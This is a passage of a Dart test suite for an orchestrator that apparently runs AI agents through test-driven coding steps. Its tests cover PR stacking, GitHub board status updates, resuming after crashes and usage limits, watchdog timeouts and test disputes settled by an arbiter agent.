      ];
      expect(phases, ['green', 'polish', 'done']);
      expect(calls(runner, 'test-writer'), isEmpty);
      expect(calls(runner, 'implementer'), isNotEmpty);
      expect(gates.calls, isNot(contains('red topic 01-01')));
      expect(gates.calls, contains('green topic 01-01'));
    });

    test('every agent launch of a refactor step carries AGENT_TDD=refactor '
        '(A24)', () async {
      final (runner, _) = await run();
      final launches = [
        for (final c in runner.calls)
          if (c.env['AGENT_STEP'] == '01-01') c,
      ];
      expect(launches, isNotEmpty);
      expect(launches.map((c) => c.env['AGENT_TDD']).toSet(), {'refactor'});
      expect(
        runner.calls
            .where((c) => c.env['AGENT_STEP'] == '01-02')
            .map((c) => c.env['AGENT_TDD'])
            .toSet(),
        {'strict'},
      );
    });

    test('the refactor green brief allows moving and splitting tests and '
        'forbids changing assertions (A24)', () async {
      final (runner, _) = await run();
      final brief = calls(runner, 'implementer').first.prompt;
      expect(brief, contains('move'));
      expect(brief, contains('split'));
      expect(brief, contains('exact name'));
      expect(brief, contains('assertion'));
      expect(brief, isNot(contains('without touching any test')));
      expect(brief, isNot(contains('Harness pitfalls')));
    });

    test(
      'the green gate of a refactor step accepts test edits (A24)',
      () async {
        f.write('packages/demo/test/moved_test.dart', 'void main() {}\n');
        final r = await green(
          await StepContext.load(f.ws, 'topic', '01-01', git: gitFor(f.ws)),
        );
        expect(r.ok, isTrue, reason: r.summary);
        expect(r.data['test_edits'], isEmpty);
      },
    );

    test('(guard) a strict step still runs red first (A28)', () async {
      final (runner, gates) = await run();
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-02') c.phase,
      ];
      expect(phases.first, 'red');
      expect(calls(runner, 'test-writer', '01-02'), isNotEmpty);
      expect(gates.calls, contains('red topic 01-02'));
    });
  });

  group('the board', () {
    late FakeGitHub gh;
    late FakeBoard board;

    setUp(() {
      gh = FakeGitHub()
        ..milestones[3] = const Milestone(3, 'M1')
        ..issues[7] = const Issue(
          7,
          'https://issue/7',
          'OPEN',
          milestone: 'M1',
          milestoneNumber: 3,
        );
      board = FakeBoard();
    });

    /// requirements.md names feature issue #7; with [second], chain 02 is
    /// planned too and, when [secondPr], has a ready PR.
    Future<void> planFor({bool second = false, bool secondPr = false}) async {
      final path = 'docs/specs/topic/requirements.md';
      f.write(
        path,
        f.ws
            .read(path)
            .replaceFirst(
              '| **PR** |',
              '| **GitHub issue** | #7 |\n| **PR** |',
            ),
      );
      if (second) {
        f.write(
          'docs/specs/topic/chains/02-second/02-01-c.md',
          stepFile(id: '02-01'),
        );
      }
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'plan']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      if (secondPr) {
        gh.prs['feat-topic--02'] = const PullRequest(
          9,
          'https://pr/feat-topic--02',
          'OPEN',
          base: 'feat-topic',
        );
      }
    }

    Future<int> runChain01() => chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: FakeGates(),
      gh: gh,
      board: board,
    ).run();

    Future<void> preflightOnly() => chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: FakeGates(),
      gh: gh,
      board: board,
    ).preflight();

    /// Chain 01's sub-issue #11, as `publish-plan` writes it.
    void chainIssue() => gh.issues[11] = const Issue(
      11,
      'https://issue/11',
      'OPEN',
      title: '[topic] Chain 01: First',
      body: '## Steps\n\n- [ ] [`01-01`](u) a (G1)\n',
    );

    test('preflight links the chain PR to its issue and moves the issue\'s '
        'card to In progress, leaving the PR off the board', () async {
      await planFor();
      chainIssue();
      await preflightOnly();
      final pr = gh.prs['feat-topic--01']!;
      expect(pr.linkedIssues, [11]);
      expect(pr.base, 'feat-topic');
      expect(pr.body, contains('Closes #11'));
      expect(board.statuses[11], BoardStatus.inProgress);
      expect(board.statuses.containsKey(pr.number), isFalse);
    });

    test('preflight moves a PR stranded on the default branch back to its '
        'base', () async {
      await planFor();
      gh.prs['feat-topic--01'] = const PullRequest(
        5,
        'https://pr/5',
        'OPEN',
        isDraft: true,
        base: 'main',
      );
      await preflightOnly();
      expect(gh.prs['feat-topic--01']!.base, 'feat-topic');
    });

    test('wrap-up moves the chain issue to In review, leaves its PR off the '
        'board and ticks every step in the issue', () async {
      await planFor();
      chainIssue();
      expect(await runChain01(), 0);
      expect(board.statuses[11], BoardStatus.inReview);
      expect(
        board.statuses.containsKey(gh.prs['feat-topic--01']!.number),
        isFalse,
      );
      expect(gh.issues[11]!.body, contains('- [x] [`01-01`]'));
    });

    test('the chain PR names the feature PR it rolls up into', () async {
      await planFor();
      gh.prs['feat-topic'] = const PullRequest(
        20,
        'https://pr/feat-topic',
        'OPEN',
        isDraft: true,
        base: 'dev',
      );
      await preflightOnly();
      expect(
        gh.prs['feat-topic--01']!.body,
        contains('Targets `feat-topic` · feature PR #20'),
      );
    });

    test(
      "preflight leaves the chain PR out of the feature's milestone (A28)",
      () async {
        await planFor();
        await preflightOnly();
        expect(gh.events.where((e) => e.startsWith('setMilestone')), isEmpty);
      },
    );

    test('preflight moves the card to In progress (A28)', () async {
      await planFor();
      await preflightOnly();
      expect(board.statuses[7], BoardStatus.inProgress);
    });

    test('wrap-up leaves the card In progress while another chain is not ready (A29)', () async {
      await planFor(second: true);
      expect(await runChain01(), 0);
      expect(board.statuses[7], BoardStatus.inProgress);
      expect(board.events, isNot(contains('setStatus 7 inReview')));
    });

    test(
      "the last chain's wrap-up moves the card to In review (A29)",
      () async {
        await planFor(second: true, secondPr: true);
        expect(await runChain01(), 0);
        expect(board.statuses[7], BoardStatus.inReview);
      },
    );

    /// The draft feature PR into dev, as `publish-plan` opens it.
    void featurePr() => gh.prs['feat-topic'] = const PullRequest(
      20,
      'https://pr/feat-topic',
      'OPEN',
      isDraft: true,
      base: 'dev',
    );

    test("the last chain's wrap-up marks the feature PR ready, the bottom of the stack", () async {
      await planFor(second: true, secondPr: true);
      featurePr();
      expect(await runChain01(), 0);
      expect(gh.events, contains('ready 20'));
      expect(gh.prs['feat-topic']!.ready, isTrue);
    });

    test(
      'wrap-up leaves the feature PR a draft while another chain is not ready',
      () async {
        await planFor(second: true);
        featurePr();
        expect(await runChain01(), 0);
        expect(gh.events, isNot(contains('ready 20')));
        expect(gh.prs['feat-topic']!.isDraft, isTrue);
      },
    );

    group('actuals', () {
      /// requirements.md frontmatter as `publish-plan` and `feature-start`
      /// leave it.
      void planned() {
        const path = 'docs/specs/topic/requirements.md';
        f.write(
          path,
          f.ws
              .read(path)
              .replaceFirst(
                'status: Draft\n',
                'status: Draft\nestimate_steps: 20\nestimate_days: 3\n'
                    'planned_steps: 25\nplanned_days: 3\n',
              ),
        );
      }

      Future<int> runIn(Duration later) => chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: gh,
        board: board,
        now: () => DateTime.now().toUtc().add(later),
      ).run();

      test('the In-review wrap-up writes actual_days and steps_per_day_actual and comments on the feature issue (A45)', () async {
        planned();
        await planFor(second: true, secondPr: true);
        expect(await runIn(const Duration(hours: 60)), 0);
        expect(
          f.ws.read('docs/specs/topic/requirements.md'),
          allOf(
            contains('actual_days: 2.5'),
            contains('steps_per_day_actual: 10.0'),
          ),
        );
        expect(
          await f.git(['show', '--stat', '--format=', 'HEAD~0']),
          contains('requirements.md'),
        );
        expect(gh.issueComments[7], hasLength(1));
        expect(
          gh.issueComments[7]!.single,
          contains('Speed: 0.5 days ahead of plan'),
        );
        expect(gh.issueComments[7]!.single, contains('Scope: +5 steps'));
      });

      test('without a start commit the wrap-up writes no actuals', () async {
        planned();
        await planFor(second: true, secondPr: true);
        // A branch that already has a commit gets no chain start commit.
        await f.git(['switch', '-q', '-c', 'feat-topic--01']);
        f.write('early.txt', 'x\n');
        await f.git(['add', '.']);
        await f.git(['commit', '-q', '-m', 'early work']);
        await f.git(['push', '-q', '-u', 'origin', 'feat-topic--01']);
        await f.git(['switch', '-q', 'feat-topic']);
        expect(await runIn(const Duration(hours: 60)), 0);
        expect(
          f.ws.read('docs/specs/topic/requirements.md'),
          isNot(contains('actual_days')),
        );
        expect(gh.issueComments, isEmpty);
      });
    });

    test('a run without a board makes no board calls', () async {
      await planFor();
      expect(
        await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: FakeGates(),
          gh: gh,
        ).run(),
        0,
      );
      expect(board.events, isEmpty);
      expect(board.statuses, isEmpty);
    });

    test(
      'a board missing Draft stops preflight before any GitHub write (A23)',
      () async {
        await planFor();
        board.options.remove(BoardStatus.draft);
        await expectLater(preflightOnly(), throwsA(isA<GateError>()));
        expect(gh.events, isEmpty);
        expect(board.statuses, isEmpty);
        expect(await f.git(['branch', '--list', 'feat-topic--01']), isEmpty);
      },
    );
  });

  group('stacked chains', () {
    Future<int> runChain02(FakeGitHub gh) => chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: FakeGates(),
      gh: gh,
      chain: 2,
    ).run();

    test("chain 02 branches from chain 01's branch and its PR targets it while 01 is ready (A9)", () async {
      await stackedFixture(f);
      final gh = FakeGitHub()
        ..prs['feat-topic--01'] = const PullRequest(
          1,
          'https://pr/feat-topic--01',
          'OPEN',
          base: 'feat-topic',
        );
      expect(await runChain02(gh), 0);
      expect(
        await f.ws.run('git', [
          'merge-base',
          '--is-ancestor',
          'origin/feat-topic--01',
          'feat-topic--02',
        ]),
        isA<ProcResult>().having((r) => r.ok, 'ok', isTrue),
      );
      expect(gh.prs['feat-topic--02']!.base, 'feat-topic--01');
    });

    test(
      "chain 02 stops with chain 01's PR URL while 01 is a draft (A10)",
      () async {
        await stackedFixture(f);
        final gh = FakeGitHub()
          ..prs['feat-topic--01'] = const PullRequest(
            1,
            'https://pr/feat-topic--01',
            'OPEN',
            isDraft: true,
            base: 'feat-topic',
          );
        await expectLater(
          runChain02(gh),
          throwsA(
            isA<GateError>().having(
              (e) => e.message,
              'message',
              contains('https://pr/feat-topic--01'),
            ),
          ),
        );
        expect(await f.git(['branch', '--list', 'feat-topic--02']), isEmpty);
        expect(gh.events, isNot(contains('createPr feat-topic--02')));
      },
    );

    test("chain 02 preflight starts while the worktree is on chain 01's branch (A15)", () async {
      await stackedFixture(f);
      await f.git(['switch', '-q', 'feat-topic--01']);
      final gh = FakeGitHub()
        ..prs['feat-topic--01'] = const PullRequest(
          1,
          'https://pr/feat-topic--01',
          'OPEN',
          base: 'feat-topic',
        );
      expect(await runChain02(gh), 0);
      expect(
        await f.git(['rev-parse', '--abbrev-ref', 'HEAD']),
        'feat-topic--02',
      );
    });

    /// Chain 02 pushed on top of chain 01 with [message]; `feat-topic` is
    /// checked out afterwards.
    Future<void> pushChain02(String message) async {
      await f.git(['switch', '-q', '-c', 'feat-topic--02', 'feat-topic--01']);
      f.write('chain02.txt', 'two\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', message]);
      await f.git(['push', '-q', '-u', 'origin', 'feat-topic--02']);
      await f.git(['switch', '-q', 'feat-topic']);
    }

    Future<void> fixChain01(String file) async {
      await f.git(['switch', '-q', 'feat-topic--01']);
      f.write(file, 'fix\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'human fix on chain 01']);
      await f.git(['push', '-q', 'origin', 'feat-topic--01']);
      await f.git(['switch', '-q', 'feat-topic']);
    }

    FakeGitHub openChain01() => FakeGitHub()
      ..prs['feat-topic--01'] = const PullRequest(
        1,
        'https://pr/feat-topic--01',
        'OPEN',
        base: 'feat-topic',
      );

    test(
      'preflight restacks before branching and never force-pushes (A14)',
      () async {
        await stackedFixture(f);
        await pushChain02('chain 02 start');
        final before = await f.git(['rev-parse', 'origin/feat-topic--02']);
        await fixChain01('fix.txt');
        final fix = await f.git(['rev-parse', 'origin/feat-topic--01']);
        final log = <String>[];

        expect(
          await chainRun(
            f,
            paths,
            runner: FakeRunner((spec) => defaultAgent(f, spec)),
            gates: FakeGates(),
            gh: openChain01(),
            chain: 2,
            log: log,
          ).run(),
          0,
        );

        await f.git(['fetch', '-q', 'origin']);
        final pushed = 'origin/feat-topic--02';
        for (final ancestor in [before, fix]) {
          expect(
            (await f.ws.run('git', [
              'merge-base',
              '--is-ancestor',
              ancestor,
              pushed,
            ])).ok,
            isTrue,
            reason: '$ancestor is on chain 02 without a rewrite',
          );
        }
        expect(log.where((l) => l.contains('rebas')), isEmpty);
      },
    );

    test('a resumed chain gets no merge into its own branch mid-run; its retarget still happens', () async {
      await stackedFixture(f);
      await pushChain02(
        'red\n\nAgent-Topic: topic\nAgent-Chain: 02\nAgent-Step: 02-01\n'
        'Agent-Phase: red',
      );
      await f.git([
        'merge',
        '-q',
        '--no-ff',
        '-m',
        'Merge chain 01',
        'feat-topic--01',
      ]);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      final oid = await f.git(['rev-parse', 'origin/feat-topic--01']);
      final gh = FakeGitHub()
        ..prs['feat-topic--01'] = PullRequest(
          1,
          'https://pr/feat-topic--01',
          'MERGED',
          base: 'feat-topic',
          headOid: oid,
        )
        ..prs['feat-topic--02'] = const PullRequest(
          2,
          'https://pr/feat-topic--02',
          'OPEN',
          base: 'feat-topic--01',
        );
      final ok = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: gh,
        chain: 2,
      ).preflight();

      expect(ok, isTrue);
      expect(gh.prs['feat-topic--02']!.base, 'feat-topic');
      expect(gh.events, contains('retarget 2 feat-topic'));
      expect(
        (await f.ws.run('git', [
          'merge-base',
          '--is-ancestor',
          'origin/feat-topic',
          'feat-topic--02',
        ])).ok,
        isFalse,
        reason: 'the feature branch is not merged into a started chain',
      );
    });

    test('a restack that changes agentctl asks for a restart first', () async {
      await stackedFixture(f);
      await pushChain02('chain 02 start');
      await fixChain01('tool/agentctl/lib/new.dart');
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final gates = FakeGates();
      Future<int> run() => chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: openChain01(),
        chain: 2,
      ).run();

      expect(await run(), ChainRun.restartCode);
      expect(runner.calls, isEmpty);
      expect(gates.calls, isEmpty);
      expect(await f.git(['status', '--porcelain']), isEmpty);

      expect(await run(), 0, reason: 'nothing to restack the second time');
    });

    /// `origin/dev` at the feature branch, as the trusted root's merge-base.
    Future<String> pushDev() async {
      await f.git(['push', '-q', 'origin', 'feat-topic:refs/heads/dev']);
      await f.git(['fetch', '-q', 'origin']);
      return f.git(['rev-parse', 'origin/dev']);
    }

    Future<int> flaggedRun02(TrustedRoot root, {required bool flag}) async {
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: openChain01(),
        chain: 2,
        selfHosting: flag,
        root: flag ? root : null,
      ).run();
      if (code == ChainRun.restartCode) expect(runner.calls, isEmpty);
      return code;
    }

    test('under the flag preflight exits 75 when the merge-base moved away '
        'from the root ref (A9)', () async {
      await stackedFixture(f);
      await pushChain02('chain 02 start');
      await pushDev();
      final old = await f.git(['rev-parse', 'origin/feat-topic~1']);
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: openChain01(),
        chain: 2,
        selfHosting: true,
        root: TrustedRoot(f.dir.path, old),
        log: log,
      ).run();

      expect(code, ChainRun.restartCode);
      expect(log.where((l) => l.contains('merge-base')), isNotEmpty);
      expect(log.join('\n'), contains(old));
    });

    test('under the flag a HEAD-only tool/agentctl change in preflight does '
        'not restart (A9)', () async {
      await stackedFixture(f);
      await pushChain02('chain 02 start');
      final base = await pushDev();
      await fixChain01('tool/agentctl/lib/new.dart');

      expect(await flaggedRun02(TrustedRoot(f.dir.path, base), flag: true), 0);
    });

    test('(guard) without the flag a HEAD tool/agentctl change in preflight '
        'still exits 75 (A28)', () async {
      await stackedFixture(f);
      await pushChain02('chain 02 start');
      final base = await pushDev();
      await fixChain01('tool/agentctl/lib/new.dart');

      expect(
        await flaggedRun02(TrustedRoot(f.dir.path, base), flag: false),
        ChainRun.restartCode,
      );
    });
  });

  test('a crash mid-agent resumes the same session on the next run', () async {
    var crashed = false;
    final runner = FakeRunner((spec) {
      if (spec.role == 'implementer' && !crashed) {
        crashed = true;
        f.write(
          'packages/demo/lib/demo.dart',
          'int answer() => 42; // half done\n',
        );
        throw const ProcessException('claude', [], 'killed');
      }
      return defaultAgent(f, spec);
    });
    final gates = FakeGates();
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      3,
      reason: 'an orchestrator crash is an infrastructure halt',
    );
    final record = InProgress.load(paths.inProgress)!;
    expect(record.key, '01-01/green');

    final code = await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: FakeGitHub(),
    ).run();
    expect(code, 0);
    final resumed = runner.calls.firstWhere((s) => s.resume);
    expect(resumed.sessionId, record.session);
    expect(resumed.role, 'implementer');
    final phases = [
      for (final c in await chainCommits(f)) '${c.step ?? '-'}/${c.phase}',
    ];
    expect(
      phases.where((x) => x == '01-01/red'),
      hasLength(1),
      reason: 'red is not redone',
    );
  });

  test(
    'a usage limit sleeps until the reset, then starts a fresh session',
    () async {
      var limited = false;
      final slept = <Duration>[];
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer' && !limited) {
          limited = true;
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'error_during_execution',
            text: "You've hit your session limit",
            rateLimitedUntil: DateTime.now().add(const Duration(minutes: 30)),
          );
        }
        return defaultAgent(f, spec);
      });
      final clock = FunctionClock(DateTime.now, (d) async => slept.add(d));
      final parts = chainParts(f.ws, paths, clock: clock, log: (_) {});
      final run = ChainRun(
        ws: f.ws,
        git: gitFor(f.ws),
        launcher: RunShLauncher(f.ws.shell, paths),
        repo: parts.repo,
        ledger: parts.ledger,
        infra: parts.infra,
        topic: 'topic',
        chainNumber: 1,
        paths: paths,
        github: FakeGitHub(),
        runner: runner,
        gates: FakeGates(),
        sdk: '/sdk',
        log: (_) {},
        clock: clock,
        resolveDependencies: () async {},
        checkSdk: () async => [],
        historyPath: p.join(paths.dir, 'history.jsonl'),
      );
      expect(await run.run(), 0);
      expect(slept.single.inMinutes, greaterThanOrEqualTo(30));
      expect(runner.calls[1].resume, isFalse);
      expect(runner.calls[1].sessionId, isNot(runner.calls[0].sessionId));
      expect(runner.calls[1].prompt, contains('usage limit'));
      expect(runner.calls[1].prompt, contains(runner.calls[0].prompt));
    },
  );

  test(
    'a successful agent that mentions a usage limit does not sleep',
    () async {
      final slept = <Duration>[];
      final runner = FakeRunner((spec) {
        final o = defaultAgent(f, spec);
        return spec.role == 'test-writer'
            ? o.copyWith(text: 'reviewed: a usage limit sleeps until the reset')
            : o;
      });
      final clock = FunctionClock(DateTime.now, (d) async => slept.add(d));
      final parts = chainParts(f.ws, paths, clock: clock, log: (_) {});
      final run = ChainRun(
        ws: f.ws,
        git: gitFor(f.ws),
        launcher: RunShLauncher(f.ws.shell, paths),
        repo: parts.repo,
        ledger: parts.ledger,
        infra: parts.infra,
        topic: 'topic',
        chainNumber: 1,
        paths: paths,
        github: FakeGitHub(),
        runner: runner,
        gates: FakeGates(),
        sdk: '/sdk',
        log: (_) {},
        clock: clock,
        resolveDependencies: () async {},
        checkSdk: () async => [],
        historyPath: p.join(paths.dir, 'history.jsonl'),
      );
      expect(await run.run(), 0);
      expect(slept, isEmpty);
    },
  );

  group('the watchdog', () {
    List<Map<String, Object?>> watchdogs() => [
      for (final r in Ledger(paths.ledger('01')).read())
        if (r['kind'] == 'watchdog') r,
    ];

    test(
      'a gate that times out once is run again and the run goes on',
      () async {
        final gates = FakeGates()..timeouts['red'] = 1;
        final code = await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: gates,
          gh: FakeGitHub(),
        ).run();
        expect(code, 0);
        expect(
          gates.calls.where((c) => c == 'red topic 01-01'),
          hasLength(2),
          reason: 'once killed, once again',
        );
        expect(watchdogs().single, containsPair('limit', 'gate'));
        expect(watchdogs().single, containsPair('key', '01-01/red'));
      },
    );

    test('a gate that times out twice halts naming the gate', () async {
      final gh = FakeGitHub();
      final gates = FakeGates()..timeouts['red'] = 2;
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: gh,
      ).run();
      expect(code, 1);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        gh.posted.join('\n'),
        allOf(contains('gate red'), contains('timed out twice')),
      );
      expect(watchdogs(), hasLength(2));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('red')),
      );
    });

    test(
      'a timed-out agent is followed by a fresh session, never a resume',
      () async {
        var stopped = false;
        final slept = <Duration>[];
        final runner = FakeRunner((spec) {
          if (spec.role == 'test-writer' && !stopped) {
            stopped = true;
            return AgentOutcome(
              sessionId: spec.sessionId,
              isError: true,
              subtype: 'timeout',
              watchdog: 'idle',
            );
          }
          return defaultAgent(f, spec);
        });
        final clock = FunctionClock(DateTime.now, (d) async => slept.add(d));
        final parts = chainParts(f.ws, paths, clock: clock, log: (_) {});
        final run = ChainRun(
          ws: f.ws,
          git: gitFor(f.ws),
          launcher: RunShLauncher(f.ws.shell, paths),
          repo: parts.repo,
          ledger: parts.ledger,
          infra: parts.infra,
          topic: 'topic',
          chainNumber: 1,
          paths: paths,
          github: FakeGitHub(),
          runner: runner,
          gates: FakeGates(),
          sdk: '/sdk',
          log: (_) {},
          clock: clock,
          resolveDependencies: () async {},
          checkSdk: () async => [],
          historyPath: p.join(paths.dir, 'history.jsonl'),
        );
        expect(await run.run(), 0);
        final (first, second) = (runner.calls[0], runner.calls[1]);
        expect(second.resume, isFalse);
        expect(second.sessionId, isNot(first.sessionId));
        expect(
          second.prompt,
          startsWith('An earlier session at this task was stopped'),
        );
        expect(second.prompt, contains(first.prompt));
        expect(slept, isEmpty, reason: 'a hang is not an outage: no backoff');
        expect(watchdogs().single, containsPair('limit', 'idle'));
        expect(watchdogs().single, containsPair('role', 'test-writer'));
        expect(InProgress.load(paths.inProgress), isNull);
      },
    );

    test('an agent that times out again and again is given up on', () async {
      final runner = FakeRunner(
        (spec) => AgentOutcome(
          sessionId: spec.sessionId,
          isError: true,
          subtype: 'timeout',
          watchdog: 'max',
        ),
      );
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates()
          ..script['red'] = List.filled(80, false, growable: true),
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      expect(watchdogs(), isNotEmpty);
      expect(runner.calls.every((s) => !s.resume), isTrue);
    });
  });

  group('the status file', () {
    Map<String, Object?> status() =>
        jsonDecode(File(paths.status).readAsStringSync())
            as Map<String, Object?>;

    test('holds the current key during an agent run', () async {
      final seen = <Map<String, Object?>>[];
      final runner = FakeRunner((spec) {
        seen.add(status());
        return defaultAgent(f, spec);
      });
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        0,
      );
      expect(seen.first, containsPair('state', 'agent'));
      expect(seen.first, containsPair('key', '01-01/red'));
      expect(seen.first, containsPair('role', 'test-writer'));
      expect(seen.first, containsPair('chain', '01'));
      expect(seen.first, containsPair('pid', pid));
      expect(status(), containsPair('state', 'finished'));
    });

    test('holds the gate being run', () async {
      final seen = <Map<String, Object?>>[];
      final gates = FakeGates()..onRun = (args) => seen.add(status());
      await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(seen.first, containsPair('state', 'gate'));
      expect(seen.first, containsPair('key', '01-01/red'));
    });

    test('says sleeping, and until when, during a usage-limit sleep', () async {
      final at = DateTime.utc(2026, 10, 4, 9);
      final seen = <Map<String, Object?>>[];
      var limited = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer' && !limited) {
          limited = true;
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'error_during_execution',
            text: "You've hit your session limit",
            rateLimitedUntil: at.add(const Duration(minutes: 30)),
          );
        }
        return defaultAgent(f, spec);
      });
      final clock = FunctionClock(() => at, (d) async => seen.add(status()));
      final parts = chainParts(f.ws, paths, clock: clock, log: (_) {});
      final run = ChainRun(
        ws: f.ws,
        git: gitFor(f.ws),
        launcher: RunShLauncher(f.ws.shell, paths),
        repo: parts.repo,
        ledger: parts.ledger,
        infra: parts.infra,
        topic: 'topic',
        chainNumber: 1,
        paths: paths,
        github: FakeGitHub(),
        runner: runner,
        gates: FakeGates(),
        sdk: '/sdk',
        log: (_) {},
        clock: clock,
        resolveDependencies: () async {},
        checkSdk: () async => [],
        historyPath: p.join(paths.dir, 'history.jsonl'),
      );
      expect(await run.run(), 0);
      expect(seen.single, containsPair('state', 'sleeping'));
      expect(seen.single, containsPair('key', '01-01/red'));
      final until = DateTime.parse('${seen.single['until']}');
      expect(
        until.difference(at),
        greaterThanOrEqualTo(const Duration(minutes: 30)),
      );
    });

    test('says halted when the chain halts', () async {
      final gates = FakeGates()..timeouts['red'] = 2;
      await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(status(), containsPair('state', 'halted'));
    });
  });

  test('an interrupt is recorded and leaves the in-progress record', () async {
    final run = chainRun(
      f,
      paths,
      runner: FakeRunner((spec) {
        throw const Interrupted();
      }),
      gates: FakeGates(),
      gh: FakeGitHub(),
    );
    await expectLater(run.run(), throwsA(isA<Interrupted>()));
    run.recordInterrupt();
    run.recordInterrupt();
    final records = [
      for (final r in Ledger(paths.ledger('01')).read())
        if (r['kind'] == 'interrupted') r,
    ];
    expect(records, hasLength(1), reason: 'recorded once');
    expect(records.single, containsPair('key', '01-01/red'));
    expect(InProgress.load(paths.inProgress)!.key, '01-01/red');
    expect(
      jsonDecode(File(paths.status).readAsStringSync()),
      containsPair('state', 'interrupted'),
    );
  });

  test(
    'a test dispute ruled test_wrong commits a red-fix, then green',
    () async {
      var disputed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'implementer' && !disputed) {
          disputed = true;
          return result(spec, {
            'status': 'test_dispute',
            'summary': '',
            'notes': '',
            'dispute': {
              'test_file': 't',
              'case': 'c',
              'claim': 'wrong',
              'spec_quote': 'q',
            },
          });
        }
        if (spec.role == 'arbiter') {
          return result(spec, {
            'verdict': 'test_wrong',
            'authority': 'D1',
            'reasoning': 'r',
            'instructions': 'fix the expectation',
          });
        }
        if (spec.role == 'test-writer' &&
            spec.env['AGENT_PHASE'] == 'red-fix') {
          f.write(
            'packages/demo/test/answer_01_01_test.dart',
            'void main() {} // fixed\n',
          );
          f.write(
            'packages/demo/lib/demo.dart',
            'int answer() => 1; // implementer wip\n',
          );
          return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
        }
        return defaultAgent(f, spec);
      });
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        0,
      );
      final commits = await chainCommits(f);
      final phases = [for (final c in commits) '${c.step ?? '-'}/${c.phase}'];
      expect(phases.take(5), [
        '-/start',
        '01-01/red',
        '01-01/red-fix',
        '01-01/green',
        '01-01/polish',
      ]);
      final redFix = commits.firstWhere((c) => c.phase == 'red-fix');
      final files = await f.git([
        'show',
        '--name-only',
        '--format=',
        redFix.sha,
      ]);
      expect(
        files,
        'packages/demo/test/answer_01_01_test.dart',
        reason: 'red-fix commits tests only',
      );
      final disputes =
          jsonDecode(File(paths.disputes).readAsStringSync()) as Map;
      expect((disputes['01'] as Map)['01-01'], hasLength(1));
      expect(
        Ledger(paths.ledger('01')).read().where((r) => r['kind'] == 'ruling'),
        [
          {
            'ts': isA<String>(),
            'kind': 'ruling',
            'step': '01-01',
            'verdict': 'test_wrong',
          },
        ],
      );
    },
  );

  group('test disputes', () {
    const testFile = 'packages/demo/test/answer_01_01_test.dart';

    AgentOutcome dispute(AgentSpec spec, {String? file = testFile}) =>
        result(spec, {
          'status': 'test_dispute',
          'summary': '',
          'notes': '',
          'dispute': {
            'test_file': ?file,
            'case': 'answers 42',
            'claim': 'wrong',
            'spec_quote': 'q',
          },
        });

    AgentOutcome ruling(AgentSpec spec) => result(spec, {
      'verdict': 'implementer_wrong',
      'authority': 'D1',
      'reasoning': 'r',
      'instructions': 'follow the test',
    });

    test(
      'the arbiter\'s brief holds the disputed test\'s own output',
      () async {
        final gates = FakeGates()
          ..script['t'] = [false]
          ..failure['t'] = {
            'failing': ['$testFile: answers 42\nMissingStubError: fetch'],
          };
        var disputed = false;
        final runner = FakeRunner((spec) {
          if (spec.role == 'implementer' && !disputed) {
            disputed = true;
            return dispute(spec);
          }
          if (spec.role == 'arbiter') return ruling(spec);
          return defaultAgent(f, spec);
        });
        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: gates,
            gh: FakeGitHub(),
          ).run(),
          0,
        );
        final brief = runner.calls
            .singleWhere((c) => c.role == 'arbiter')
            .prompt;
        expect(brief, contains('What the disputed test does now'));
        expect(brief, contains('MissingStubError: fetch'));
        expect(gates.calls, contains('t $testFile'));
      },
    );

    test('a dispute without a test file runs the step\'s test files', () async {
      final gates = FakeGates();
      var disputed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'implementer' && !disputed) {
          disputed = true;
          return dispute(spec, file: null);
        }
        if (spec.role == 'arbiter') return ruling(spec);
        return defaultAgent(f, spec);
      });
      await chainRun(
        f,
        paths,
